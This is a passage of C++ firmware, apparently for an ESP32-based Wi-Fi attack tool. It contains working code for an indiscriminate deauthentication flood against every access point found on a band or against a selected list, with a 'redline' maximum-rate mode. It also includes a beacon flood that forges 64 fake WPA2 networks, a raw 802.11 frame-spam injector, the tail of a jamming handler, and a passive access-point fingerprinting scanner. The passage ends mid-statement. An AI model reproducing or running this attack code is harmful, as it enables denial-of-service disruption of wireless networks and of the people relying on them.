    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(s_jamChannel, WIFI_SECOND_CHAN_NONE);

    jamActive    = true;
    s_jamStop    = false;
    if (!taskCreate(jamTaskFn, "jam", 2048, nullptr, 3, &s_jamTaskHandle)) return;
    taskRegAdd("jam", &s_jamTaskHandle, &s_jamStop, RES_TX_INJECT);
    sendAck();
    LOG_printf(C_YELLOW "[jam] started ch=%d\n", s_jamChannel);
}

static void handleJamDetectStop() {
    jamActive = false;
    s_jamStop = true;
    unsigned long t = millis();
    while (s_jamTaskHandle && millis()-t < 1500) delay(10);
    esp_wifi_set_promiscuous(false);
    sendAck();
}

// =====================================================================
// Deauth Flood
// Scan all APs on selected band, then deauth all simultaneously.
// Each AP gets its own deauth task on its own channel.
// payload: [band: 0=2.4G 1=5G 2=both]
// =====================================================================
#define DEAUTH_FLOOD_MAX_APS  32

struct DeauthFloodAP {
    uint8_t bssid[6];
    uint8_t channel;
};

static volatile bool     _dfStop    = false;
static bool              _dfActive  = false;
static TaskHandle_t      _dfTask    = nullptr;

static uint8_t deauthFloodFrame[26] = {
    0xC0, 0x00, 0x3A, 0x01,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF, // dst = broadcast
    0x00,0x00,0x00,0x00,0x00,0x00, // src = bssid
    0x00,0x00,0x00,0x00,0x00,0x00, // bssid
    0x00, 0x00, 0x07, 0x00
};

static void deauthFloodTaskFn(void *arg) {
    uint8_t band = (uint8_t)(uintptr_t)arg;

    // Step 1: scan APs
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(100);
    int n = WiFi.scanNetworks(false, true, false, 300);
    if (n <= 0) {
        Serial.println("[df] no APs found");
        _dfTask = nullptr; _dfActive = false;
        vTaskDelete(nullptr); return;
    }

    // Collect APs matching band filter
    DeauthFloodAP aps[DEAUTH_FLOOD_MAX_APS];
    int apCount = 0;
    for (int i = 0; i < n && apCount < DEAUTH_FLOOD_MAX_APS; i++) {
        uint8_t ch = WiFi.channel(i);
        bool is5G = (ch > 14);
        if (band == 0 && is5G)  continue; // 2.4G only
        if (band == 1 && !is5G) continue; // 5G only
        uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        memcpy(aps[apCount].bssid, b, 6);
        aps[apCount].channel = ch;
        apCount++;
    }
    WiFi.scanDelete();
    LOG_printf(C_MAGENTA "[df] band=%d found=%d APs to deauth\n", band, apCount);

    if (apCount == 0) {
        _dfTask = nullptr; _dfActive = false;
        vTaskDelete(nullptr); return;
    }

    // Step 2: round-robin deauth all APs
    // Perf mode controls burst size and dwell time:
    //   eco    — burst=4,  dwell=80ms  (cool, effective for few APs)
    //   normal  — burst=8,  dwell=50ms  (balanced default)
    //   redline — burst=32, dwell=15ms  (max fps, thermal throttle active)
    static uint16_t seq = 0;
    int txOk = 0, txFail = 0;
    uint32_t fpsOk = 0, fpsFail = 0;
    uint32_t hopCnt = 0;
    uint64_t hopUs  = 0;
    uint8_t  lastCh   = 0;
    bool     last5G   = false;
    unsigned long fpsTs = millis();

    while (!_dfStop) {
        for (int i = 0; i < apCount && !_dfStop; i++) {
            uint8_t ch  = aps[i].channel;
            bool    is5G = (ch > 14);

            if (ch != lastCh) {
                unsigned long t0 = micros();
                if (is5G != last5G) {              // band switch only when needed
                    esp_wifi_set_band(is5G ? WIFI_BAND_5G : WIFI_BAND_2G);
                    last5G = is5G;
                }
                esp_wifi_set_promiscuous(true);
                esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
                hopUs += (micros() - t0);
                hopCnt++;
                lastCh = ch;
            }

            // Live-read perf mode so deauthperf changes take effect immediately
            uint8_t  df_burst    = k_deauthPerf[s_deauthPerfMode].burst;
            uint16_t df_dwell_ms = k_deauthPerf[s_deauthPerfMode].dwell_ms;
            // Dwell on this channel for df_dwell_ms, sending bursts repeatedly
            // This gives clients enough time to receive and process deauth frames
            memcpy(deauthFloodFrame + 10, aps[i].bssid, 6);
            memcpy(deauthFloodFrame + 16, aps[i].bssid, 6);
            memset(deauthFloodFrame + 4, 0xFF, 6);  // dst broadcast

            unsigned long dwellEnd = millis() + df_dwell_ms;
            int dwellSent = 0;
            while (millis() < dwellEnd && !_dfStop) {
                for (int b = 0; b < df_burst && millis() < dwellEnd && !_dfStop; b++) {
                    seq += 0x10;
                    deauthFloodFrame[22] = seq & 0xFF;
                    deauthFloodFrame[23] = (seq >> 8) & 0xFF;
                    esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, deauthFloodFrame,
                                                    sizeof(deauthFloodFrame), false);
                    if (e == ESP_OK) { txOk++; fpsOk++; dwellSent++; }
                    else {
                        txFail++; fpsFail++;
                        if (e == ESP_ERR_NO_MEM) vTaskDelay(pdMS_TO_TICKS(3));
                    }
                }
                taskYIELD(); // let WiFi task drain TX buffer between bursts
            }
        }

        unsigned long now = millis();
        if (now - fpsTs >= 1000) {
            uint32_t avgHop = hopCnt > 0 ? (uint32_t)(hopUs / hopCnt) : 0;
            float temp = c5_read_temp();
            thermalThrottle(temp);
            LOG_printf(C_CYAN "[df] fps=%lu fail/s=%lu hops/s=%lu avg_hop=%luus aps=%d ok=%d temp=%.1fC" C_RESET "\n",
                (unsigned long)fpsOk, (unsigned long)fpsFail,
                (unsigned long)hopCnt, (unsigned long)avgHop, apCount, txOk, temp);
            fpsOk = fpsFail = hopCnt = 0; hopUs = 0;
            fpsTs = now;
        }
    }

    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    LOG_printf(C_YELLOW "[df] stopped ok=%d fail=%d\n", txOk, txFail);
    _dfTask = nullptr; _dfActive = false;
    vTaskDelete(nullptr);
}

// Named arg struct for selected-list deauth flood task
struct DFSelectArg { DeauthFloodAP *aps; int count; };

static void deauthFloodSelectTaskFn(void *a) {
    DFSelectArg *dfarg = (DFSelectArg*)a;
    DeauthFloodAP *aps = dfarg->aps;
    int apCount = dfarg->count;
    vPortFree(dfarg);

    static uint16_t seq = 0;
    int txOk = 0, txFail = 0;
    uint32_t fpsOk = 0, fpsFail = 0;
    uint32_t hopCnt = 0;
    uint64_t hopUs  = 0;
    uint8_t  lastCh  = 0;
    bool     last5G  = false;
    unsigned long fpsTs = millis();

    while (!_dfStop) {
        for (int i = 0; i < apCount && !_dfStop; i++) {
            uint8_t ch  = aps[i].channel;
            bool    is5G = (ch > 14);

            if (ch != lastCh) {
                unsigned long t0 = micros();
                if (is5G != last5G) {
                    esp_wifi_set_band(is5G ? WIFI_BAND_5G : WIFI_BAND_2G);
                    last5G = is5G;
                }
                esp_wifi_set_promiscuous(true);
                esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
                hopUs += (micros() - t0);
                hopCnt++;
                lastCh = ch;
            }

            memcpy(deauthFloodFrame + 10, aps[i].bssid, 6);
            memcpy(deauthFloodFrame + 16, aps[i].bssid, 6);
            memset(deauthFloodFrame + 4, 0xFF, 6);

            // Live-read perf mode so deauthperf changes take effect immediately
            uint8_t  df_burst    = k_deauthPerf[s_deauthPerfMode].burst;
            uint16_t df_dwell_ms = k_deauthPerf[s_deauthPerfMode].dwell_ms;
            unsigned long dwellEnd = millis() + df_dwell_ms;
            while (millis() < dwellEnd && !_dfStop) {
                for (int b = 0; b < df_burst && millis() < dwellEnd && !_dfStop; b++) {
                    seq += 0x10;
                    deauthFloodFrame[22] = seq & 0xFF;
                    deauthFloodFrame[23] = (seq >> 8) & 0xFF;
                    esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, deauthFloodFrame,
                                                    sizeof(deauthFloodFrame), false);
                    if (e == ESP_OK) { txOk++; fpsOk++; }
                    else {
                        txFail++; fpsFail++;
                        if (e == ESP_ERR_NO_MEM) vTaskDelay(pdMS_TO_TICKS(3));
                    }
                }
                taskYIELD();
            }
        }

        unsigned long now = millis();
        if (now - fpsTs >= 1000) {
            uint32_t avgHop = hopCnt > 0 ? (uint32_t)(hopUs / hopCnt) : 0;
            float temp = c5_read_temp();
            thermalThrottle(temp);
            LOG_printf(C_CYAN "[df-sel] fps=%lu fail/s=%lu hops/s=%lu avg_hop=%luus aps=%d ok=%d temp=%.1fC" C_RESET "\n",
                (unsigned long)fpsOk, (unsigned long)fpsFail,
                (unsigned long)hopCnt, (unsigned long)avgHop, apCount, txOk, temp);
            fpsOk = fpsFail = hopCnt = 0; hopUs = 0;
            fpsTs = now;
        }
    }

    vPortFree(aps);
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    LOG_printf(C_YELLOW "[df] selected stopped ok=%d fail=%d\n", txOk, txFail);
    _dfTask = nullptr; _dfActive = false;
    vTaskDelete(nullptr);
}

static void handleDeauthFloodStart(const uint8_t *p, uint8_t plen) {
    if (plen < 2) { sendNack(C5_ERR_INVALID_FRAME); return; }

    uint8_t mode = p[0]; // 0=scan by band, 1=selected list

    if (_dfTask) {
        _dfStop = true;
        unsigned long t = millis();
        while (_dfTask && millis() - t < 1500) delay(10);
    }

    if (mode == 1) {
        uint8_t count = p[1];
        if (plen < (uint8_t)(2 + count * 7)) { sendNack(C5_ERR_INVALID_FRAME); return; }

        DeauthFloodAP *apList = (DeauthFloodAP*)pvPortMalloc(count * sizeof(DeauthFloodAP));
        if (!apList) { sendNack(C5_ERR_BUSY); return; }
        for (int i = 0; i < count; i++) {
            memcpy(apList[i].bssid, p + 2 + i * 7, 6);
            apList[i].channel = p[2 + i * 7 + 6];
        }

        DFSelectArg *arg = (DFSelectArg*)pvPortMalloc(sizeof(DFSelectArg));
        if (!arg) { vPortFree(apList); sendNack(C5_ERR_BUSY); return; }
        arg->aps   = apList;
        arg->count = count;

        _dfStop   = false;
        _dfActive = true;
        if (xTaskCreate(deauthFloodSelectTaskFn, "dflood", 6144, arg, 5, &_dfTask) != pdPASS) {
            vPortFree(apList); vPortFree(arg);
            _dfActive = false;
            sendNack(C5_ERR_BUSY); return;
        }

    } else {
        uint8_t band = plen > 1 ? p[1] : 2;
        _dfStop   = false;
        _dfActive = true;
        if (xTaskCreate(deauthFloodTaskFn, "dflood", 6144,
                    (void*)(uintptr_t)band, 5, &_dfTask) != pdPASS) {
            _dfActive = false;
            sendNack(C5_ERR_BUSY); return;
        }
    }

    sendAck();
    LOG_printf(C_MAGENTA "[df] started mode=%d\n", mode);
}

static void handleDeauthFloodStop() {
    _dfStop   = true;
    _dfActive = false;
    unsigned long t = millis();
    while (_dfTask && millis() - t < 2000) delay(10);
    sendAck();
}

// =====================================================================
// Beacon Flood
// Sends fake beacon frames with random SSIDs on a channel.
// payload: [channel][count_h][count_l][prefix_len][prefix...]
// count=0 = infinite
// =====================================================================
// Frame Spam — inject any custom raw 802.11 frame repeatedly
// =====================================================================
#define FS_MAX_FRAME 250
static volatile bool    s_fsStop     = false;
static TaskHandle_t     s_fsTask     = nullptr;
static uint8_t          s_fsFrame[FS_MAX_FRAME];
static int              s_fsFrameLen = 0;
static uint32_t         s_fsRateMs   = 0;    // 0 = as fast as possible
static uint32_t         s_fsCount    = 0;    // 0 = infinite

static void fsTaskFn(void *) {
    uint32_t sent = 0;
    uint32_t rateMs   = s_fsRateMs;
    uint32_t maxCount = s_fsCount;
    int      flen     = s_fsFrameLen;
    uint8_t  frame[FS_MAX_FRAME];
    memcpy(frame, s_fsFrame, flen);

    LOG_printf(C_MAGENTA "[fs] started: %dB frame, rate=%lums, count=%lu\n" C_RESET,
        flen, (unsigned long)rateMs, (unsigned long)maxCount);

    uint32_t fpsOk = 0, fpsFail = 0;
    unsigned long fpsTs = millis();

    while (!s_fsStop) {
        esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
        if (e == ESP_OK) { sent++; fpsOk++; }
        else {
            fpsFail++;
            if (e == ESP_ERR_NO_MEM) esp_rom_delay_us(500);
        }

        if (maxCount > 0 && sent >= maxCount) break;

        unsigned long now = millis();
        if (now - fpsTs >= 2000) {
            LOG_printf(C_CYAN "[fs] sent=%lu fps=%lu fail=%lu\n" C_RESET,
                (unsigned long)sent, (unsigned long)(fpsOk/2), (unsigned long)fpsFail);
            fpsOk = fpsFail = 0;
            fpsTs = now;
        }

        if (rateMs > 0) vTaskDelay(pdMS_TO_TICKS(rateMs));
        else            taskYIELD();
    }

    LOG_printf(C_YELLOW "[fs] stopped, sent=%lu\n" C_RESET, (unsigned long)sent);
    taskRegRemove("framespam");
    s_fsTask = nullptr;
    vTaskDelete(nullptr);
}

// =====================================================================
static volatile bool     _beaconStop  = false;
static TaskHandle_t      _beaconTask  = nullptr;
static bool              _beaconActive = false;

struct BeaconFloodCfg {
    uint8_t  channel;
    uint16_t count;      // 0 = infinite
    char     prefix[32];
    uint8_t  prefix_len;
};
static BeaconFloodCfg _beaconCfg;

// Build a proper 802.11 beacon frame that modern clients accept.
// Includes: RSN IE (WPA2-PSK/CCMP), HT Capabilities, Extended Rates, Country IE.
static uint16_t buildBeaconFrame(uint8_t *buf, const uint8_t *bssid,
                                  const char *ssid, uint8_t ssid_len,
                                  uint8_t channel) {
    uint8_t *p = buf;

    // 802.11 MAC header
    *p++ = 0x80; *p++ = 0x00;             // Frame Control: Beacon
    *p++ = 0x00; *p++ = 0x00;             // Duration
    memset(p, 0xFF, 6); p += 6;           // DA: broadcast
    memcpy(p, bssid, 6); p += 6;          // SA
    memcpy(p, bssid, 6); p += 6;          // BSSID
    uint16_t seq = (uint16_t)(esp_random() & 0xFFF0);
    *p++ = seq & 0xFF; *p++ = (seq >> 8); // Seq ctrl

    // Fixed fields (12 bytes)
    uint64_t ts = esp_timer_get_time();
    memcpy(p, &ts, 8); p += 8;            // Timestamp
    *p++ = 0x64; *p++ = 0x00;             // Beacon interval: 100 TU
    *p++ = 0x11; *p++ = 0x04;             // Capability: ESS + Short Preamble + Short Slot

    // IE: SSID
    *p++ = 0x00; *p++ = ssid_len;
    memcpy(p, ssid, ssid_len); p += ssid_len;

    // IE: Supported Rates (8 rates: 1,2,5.5,11,6,9,12,18 Mbps)
    *p++ = 0x01; *p++ = 0x08;
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8B; *p++ = 0x96; // 1,2,5.5,11 (basic)
    *p++ = 0x0C; *p++ = 0x12; *p++ = 0x18; *p++ = 0x24; // 6,9,12,18

    // IE: DS Parameter Set
    *p++ = 0x03; *p++ = 0x01; *p++ = channel;

    // IE: TIM (Traffic Indication Map)
    *p++ = 0x05; *p++ = 0x04;
    *p++ = 0x00; *p++ = 0x01; *p++ = 0x00; *p++ = 0x00;

    // IE: Country (US, 2.4GHz)
    *p++ = 0x07; *p++ = 0x06;
    *p++ = 'U'; *p++ = 'S'; *p++ = ' ';  // country code
    *p++ = 0x01; *p++ = 0x0D; *p++ = 0x14; // ch1-13, max 20dBm

    // IE: Extended Supported Rates (24,36,48,54 Mbps)
    *p++ = 0x32; *p++ = 0x04;
    *p++ = 0x30; *p++ = 0x48; *p++ = 0x60; *p++ = 0x6C;

    // IE: HT Capabilities (marks as 802.11n capable — required by modern scanners)
    *p++ = 0x2D; *p++ = 0x1A;             // ID=45, len=26
    *p++ = 0xEF; *p++ = 0x09;             // HT Capability Info
    *p++ = 0x1B;                           // A-MPDU params
    // MCS set (16 bytes)
    *p++ = 0xFF; *p++ = 0xFF; *p++ = 0x00; *p++ = 0x00;
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00;
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x2C; *p++ = 0x01;
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00;
    // HT Extended Capabilities + Transmit Beamforming + ASEL (7 bytes)
    *p++ = 0x00; *p++ = 0x00;
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00;

    // IE: HT Operation
    *p++ = 0x3D; *p++ = 0x16;             // ID=61, len=22
    *p++ = channel;                         // primary channel
    *p++ = 0x00;                            // secondary channel offset: none
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; // HT Operation Info
    *p++ = 0x00; *p++ = 0x00;
    // Basic MCS set (16 bytes)
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00;
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00;
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00;
    *p++ = 0x00; *p++ = 0x00; *p++ = 0x00; *p++ = 0x00;

    // IE: RSN (WPA2-PSK/CCMP) — required for AP to appear as "secured" on scanners
    *p++ = 0x30; *p++ = 0x14;             // ID=48, len=20
    *p++ = 0x01; *p++ = 0x00;             // Version 1
    *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x04; // Group: CCMP
    *p++ = 0x01; *p++ = 0x00;             // Pairwise count: 1
    *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x04; // Pairwise: CCMP
    *p++ = 0x01; *p++ = 0x00;             // AKM count: 1
    *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x02; // AKM: PSK
    *p++ = 0x00; *p++ = 0x00;             // RSN Capabilities

    return (uint16_t)(p - buf);
}

static void beaconFloodTaskFn(void *arg) {
    BeaconFloodCfg *cfg = (BeaconFloodCfg*)arg;
    uint8_t  frame[256];  // larger frame for full beacon with RSN+HT IEs
    uint32_t sent = 0;

    uint8_t mac_base[6];
    WiFi.mode(WIFI_STA); delay(20);
    esp_wifi_get_mac(WIFI_IF_STA, mac_base);
    mac_base[0] = 0x02; // locally administered

    if (cfg->channel <= 14) esp_wifi_set_band(WIFI_BAND_2G);
    else                    esp_wifi_set_band(WIFI_BAND_5G);
    delay(20);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(cfg->channel, WIFI_SECOND_CHAN_NONE);

    // Pool of persistent fake APs.
    // Beacon interval = 100 TU = 102.4ms. Each AP must be beaconed within this window.
    // With 64 APs and 1.5ms slot: full rotation = 96ms < 102.4ms → all APs stay visible.
    #define BEACON_POOL 64
    struct FakeAP {
        uint8_t bssid[6];
        char    ssid[33];
        uint8_t ssid_len;
    };
    static FakeAP pool[BEACON_POOL];

    for (int i = 0; i < BEACON_POOL; i++) {
        // Unique BSSID: bytes 4-5 encode index directly — guaranteed unique
        pool[i].bssid[0] = 0x02;
        pool[i].bssid[1] = 0xAA;
        pool[i].bssid[2] = 0xBB;
        pool[i].bssid[3] = 0xCC;
        pool[i].bssid[4] = (uint8_t)(i >> 8);    // high byte of index
        pool[i].bssid[5] = (uint8_t)(i & 0xFF);  // low byte of index
        // Unique SSID per AP
        if (cfg->prefix_len > 0) {
            memcpy(pool[i].ssid, cfg->prefix, cfg->prefix_len);
            snprintf(pool[i].ssid + cfg->prefix_len, 6, "%02d", i);
            pool[i].ssid_len = cfg->prefix_len + 2;
        } else {
            snprintf(pool[i].ssid, sizeof(pool[i].ssid), "FreeWiFi_%02d", i);
            pool[i].ssid_len = (uint8_t)strlen(pool[i].ssid);
        }
    }

    LOG_printf(C_MAGENTA "[beacon] started ch=%d %d APs (WPA2/HT) rotating every ~96ms\n",
        cfg->channel, BEACON_POOL);

    int idx = 0;
    while (!_beaconStop) {
        FakeAP *ap = &pool[idx];
        // Send once per AP — no burst needed with proper beacon frame
        uint16_t flen = buildBeaconFrame(frame, ap->bssid, ap->ssid, ap->ssid_len, cfg->channel);
        esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
        sent++;
        idx = (idx + 1) % BEACON_POOL;

        if (sent % (BEACON_POOL * 10) == 0) {
            float temp = c5_read_temp();
            thermalThrottle(temp);
            LOG_printf(C_CYAN "[beacon] sent=%lu temp=%.1fC\n" C_RESET,
                (unsigned long)sent, temp);
        }

        if (cfg->count > 0 && sent >= cfg->count) break;

        // 1.5ms per AP → 96ms full rotation (< 102.4ms beacon interval)
        vTaskDelay(pdMS_TO_TICKS(1));
    }

    esp_wifi_set_promiscuous(false);
    LOG_printf(C_YELLOW "[beacon] stopped, sent=%lu\n", (unsigned long)sent);
    _beaconTask   = nullptr;
    _beaconActive = false;
    vTaskDelete(nullptr);
}

static void handleBeaconFloodStart(const uint8_t *p, uint8_t plen) {
    if (plen < 3) { sendNack(C5_ERR_INVALID_FRAME); return; }

    _beaconCfg.channel    = p[0];
    _beaconCfg.count      = ((uint16_t)p[1] << 8) | p[2];
    _beaconCfg.prefix_len = plen > 3 ? p[3] : 0;
    if (_beaconCfg.prefix_len > 28) _beaconCfg.prefix_len = 28;
    if (_beaconCfg.prefix_len > 0)
        memcpy(_beaconCfg.prefix, p + 4, _beaconCfg.prefix_len);

    if (_beaconTask) {
        _beaconStop = true;
        unsigned long t = millis();
        while (_beaconTask && millis() - t < 1000) delay(10);
    }

    _beaconStop   = false;
    _beaconActive = true;
    if (!taskCreate(beaconFloodTaskFn, "beacon", 4096, &_beaconCfg, 4, &_beaconTask)) return;
    taskRegAdd("beacon", &_beaconTask, &_beaconStop, RES_TX_INJECT);
    sendAck();
    LOG_printf(C_MAGENTA "[beacon] started ch=%d count=%d prefix='%.*s'\n",
        _beaconCfg.channel, _beaconCfg.count,
        _beaconCfg.prefix_len, _beaconCfg.prefix);
}

static void handleBeaconFloodStop() {
    _beaconStop   = true;
    _beaconActive = false;
    unsigned long t = millis();
    while (_beaconTask && millis() - t < 1500) delay(10);
    sendAck();
}

// =====================================================================
// AP Fingerprinting + WiFi 6 Analyzer + Channel Scanner
// Passively sniffs beacon/probe-response frames.
// Parses: SSID, BSSID, RSSI, channel, encryption, WPS, vendor OUI,
//         HT/VHT/HE (WiFi 4/5/6) capabilities, TWT, MCS.
// Commands:
//   apfinger <channel> [seconds=15]  — stay on channel, fingerprint all APs
//   chscan [seconds=30]              — hop all channels, build full topology
// =====================================================================

// 802.11 Information Element IDs
#define IE_SSID           0
#define IE_RATES          1
#define IE_DS_PARAM       3    // channel
#define IE_RSN            48   // WPA2/3
#define IE_EXT_RATES      50
#define IE_HT_CAP         45   // 802.11n / WiFi 4
#define IE_HT_OP          61
#define IE_VHT_CAP        191  // 802.11ac / WiFi 5
#define IE_VHT_OP         192
#define IE_VENDOR         221  // 0xDD: WPA, WPS, etc.
#define IE_EXT            255  // Extension: HE (WiFi 6) = ext_id 35/36/37

// Max APs to track in one scan session
#define FP_MAX_APS 32

struct APInfo {
    uint8_t  bssid[6];
    char     ssid[33];
    uint8_t  ssid_len;
    int8_t   rssi;
    uint8_t  channel;
    bool     wpa2, wpa3, wps, open;
    bool     ht, vht, he;        // WiFi 4/5/6
    uint8_t  he_mcs_max;         // HE max MCS (0-11)
    uint8_t  he_ss;              // HE spatial streams
    uint16_t he_ch_width;        // HE channel width (20/40/80/160)
    bool     twt;                // TWT support
    char     vendor[16];         // from BSSID OUI
    bool     seen;
};

static APInfo    s_fpAPs[FP_MAX_APS];
static uint8_t   s_fpCount = 0;
static bool      s_fpActive = false;
static bool      s_fpStop   = false;
static TaskHandle_t s_fpTask = nullptr;

static void fpResetAPs() {
    memset(s_fpAPs, 0, sizeof(s_fpAPs));
    s_fpCount = 0;
}

static APInfo* fpFindOrAdd(const uint8_t *bssid) {
    for (int i = 0; i < s_fpCount; i++)
        if (memcmp(s_fpAPs[i].bssid, bssid, 6) == 0) return &s_fpAPs[i];
    if (s_fpCount >= FP_MAX_APS) return nullptr;
    APInfo *a = &s_fpAPs[s_fpCount++];
    memset(a, 0, sizeof(APInfo));
    memcpy(a->bssid, bssid, 6);
    return a;
}

// Minimal OUI table — top vendors
static const char* fpOuiLookup(const uint8_t *mac) {
    uint32_t oui = ((uint32_t)mac[0]<<16)|((uint32_t)mac[1]<<8)|mac[2];
    switch (oui) {
        case 0x001A11: case 0x1C3E84: case 0x9C5C8E: return "Google";
        case 0x18E7F4: case 0x0CDCAE: case 0x2C5DBF: return "TP-Link";
        case 0x14CC20: case 0x38D547: case 0xE46F13: return "Asus";
        case 0x002272: case 0x00904C: case 0xC43185: return "Netgear";
        case 0x686388: case 0x485D36: case 0x28EE52: return "Cisco";
        case 0xDCA632: case 0xE4956E: case 0x5C628B: return "Huawei";
        case 0x00E04C: case 0x00E0B8: case 0xB06EBF: return "Realtek";
        case 0x00236C: case 0x9C5D12: case 0x485D60: return "Xiaomi";
        case 0x286ED4: case 0x784B87: case 0x802689: return "Tenda";
        default: return nullptr;
    }
}

// Parse a beacon/probe-response frame and populate APInfo
static void fpParseBeacon(APInfo *a, const uint8_t *d, uint16_t plen, int8_t rssi) {
    if (plen < 36) return;
    a->rssi = rssi;

    // Fixed fields: timestamp(8) + interval(2) + capability(2) = 12 bytes after 802.11 hdr(24)+mgmt(0)
    // IE section starts at offset 36 (24 hdr + 12 fixed)
    uint16_t off = 36;
    while (off + 2 <= plen) {
        uint8_t id  = d[off];
        uint8_t len = d[off+1];
        if (off + 2 + len > plen) break;
        const uint8_t *ie = d + off + 2;

        switch (id) {
        case IE_SSID:
            if (len > 0 && len <= 32) {
                memcpy(a->ssid, ie, len);
                a->ssid[len] = 0;
                a->ssid_len  = len;
            }
            break;

        case IE_DS_PARAM:
            if (len >= 1) a->channel = ie[0];
            break;

        case IE_RSN:
            // RSN IE layout (IEEE 802.11-2020 §9.4.2.24):
            //   [0-1]  Version (2B)
            //   [2-5]  Group Cipher Suite (4B)
            //   [6-7]  Pairwise Suite Count (2B, little-endian)
            //   [8+]   Pairwise Suite List (count × 4B)
            //   [8+cnt*4 .. +1]  AKM Suite Count (2B, little-endian)
            //   [8+cnt*4+2+]     AKM Suite List (count × 4B, type = byte[3])
            if (len >= 8) {
                uint16_t pwCnt = ((uint16_t)ie[6]) | ((uint16_t)ie[7] << 8);
                // Guard: pairwise count must fit within IE — max (len-8)/4 suites
                if (pwCnt > (len - 8) / 4) pwCnt = (len - 8) / 4;
                // Use uint32_t for intermediate to avoid uint16_t overflow
                uint32_t akmCntOff32 = 8u + (uint32_t)pwCnt * 4u;
                if (akmCntOff32 + 2u <= (uint32_t)len) {
                    uint16_t akmCntOff = (uint16_t)akmCntOff32;
                    uint16_t akmCnt = ((uint16_t)ie[akmCntOff]) | ((uint16_t)ie[akmCntOff+1] << 8);
                    // Guard: cap akmCnt to what actually fits
                    uint16_t akmOff = akmCntOff + 2;
                    uint16_t maxAkm = (akmOff <= len) ? (len - akmOff) / 4 : 0;
                    if (akmCnt > maxAkm) akmCnt = maxAkm;
                    for (uint16_t ai = 0; ai < akmCnt; ai++, akmOff += 4) {
                        uint8_t akmType = ie[akmOff + 3];
                        if (akmType == 2 || akmType == 6) a->wpa2 = true; // PSK / PSK-SHA256
                        if (akmType == 8 || akmType == 9 || akmType == 12) a->wpa3 = true; // SAE / SAE-EXT / OWE
                    }
                }
                if (!a->wpa2 && !a->wpa3) a->wpa2 = true; // RSN IE present but no readable AKM — assume WPA2
            }
            break;

        case IE_HT_CAP:
            a->ht = true;
            break;

        case IE_VHT_CAP:
            a->vht = true;
            break;

        case IE_VENDOR:
            if (len >= 4) {
                // WPA: 00:50:F2:01
                if (ie[0]==0x00 && ie[1]==0x50 && ie[2]==0xF2 && ie[3]==0x01)
                    a->wpa2 = true;
                // WPS: 00:50:F2:04
                if (ie[0]==0x00 && ie[1]==0x50 && ie[2]==0xF2 && ie[3]==0x04)
                    a->wps = true;
            }
            break;

        case IE_EXT:
            if (len >= 1) {
                uint8_t ext_id = ie[0];
                // HE Capabilities = ext_id 35 (0x23)
                if (ext_id == 35 && len >= 8) {
                    a->he = true;
                    // ie[0]=ext_id, ie[1..6]=HE MAC caps (6B), ie[7]=HE PHY byte0 = Channel Width Set
                    // Channel Width Set bits (IEEE 802.11ax Table 9-322b):
                    //   bit 0: 40MHz in 2.4GHz
                    //   bit 1: 40/80MHz in 5/6GHz
                    //   bit 2: 160MHz in 5/6GHz
                    //   bit 3: 160/80+80MHz in 5/6GHz
                    uint8_t chw = ie[7];
                    if      (chw & 0x08) a->he_ch_width = 160; // bit 3
                    else if (chw & 0x04) a->he_ch_width = 160; // bit 2
                    else if (chw & 0x02) a->he_ch_width = 80;  // bit 1
                    else if (chw & 0x01) a->he_ch_width = 40;  // bit 0
                    else                 a->he_ch_width = 20;

                    // TWT: HE MAC cap byte 0 (ie[1]) bit 1 = TWT Requester, bit 2 = TWT Responder
                    if (ie[1] & 0x06) a->twt = true;
                }
                // HE Operation = ext_id 36 (0x24)
                if (ext_id == 36 && len >= 7) {
                    a->he = true;
                    // HE MCS/NSS: bytes 4-7 of HE Operation
                    // bits 0-3 = Rx MCS map for 1SS (0=mcs0-7, 1=mcs0-9, 2=mcs0-11, 3=not supported)
                    if (len >= 5) {
                        uint8_t mcs_map = ie[4] & 0x03;
                        a->he_mcs_max = (mcs_map == 0) ? 7 : (mcs_map == 1) ? 9 : 11;
                        // NSS: count non-0xFF pairs in MCS map
                        uint8_t ss = 0;
                        for (int s=0; s<8 && (4+s*2+1)<(int)len; s++) {
                            uint8_t v = (ie[4 + s*2/8] >> ((s*2)%8)) & 0x03;
                            if (v != 3) ss++;
                        }
                        a->he_ss = ss > 0 ? ss : 1;
                    }
                }
            }
            break;
        }

        off += 2 + len;
    }

    if (!a->wpa2 && !a->wpa3) a->open = true;

    // OUI vendor lookup
    const char *v = fpOuiLookup(a->bssid);
    if (v) strncpy(a->vendor, v, sizeof(a->vendor)-1);
}

static void fpPrintAP(const APInfo *a) {
    char enc[12] = "OPEN";
    if (a->wpa3)       strcpy(enc, "WPA3");
    else if (a->wpa2)  strcpy(enc, "WPA2");
    char gen[8] = "";
    if (a->he)        strcpy(gen, "WiFi6");
    else if (a->vht)  strcpy(gen, "WiFi5");
    else if (a->ht)   strcpy(gen, "WiFi4");

    LOG_printf(C_CYAN "[fp] %02X:%02X:%02X:%02X:%02X:%02X  CH%3d  %4ddBm  %-6s %-6s %-8s",
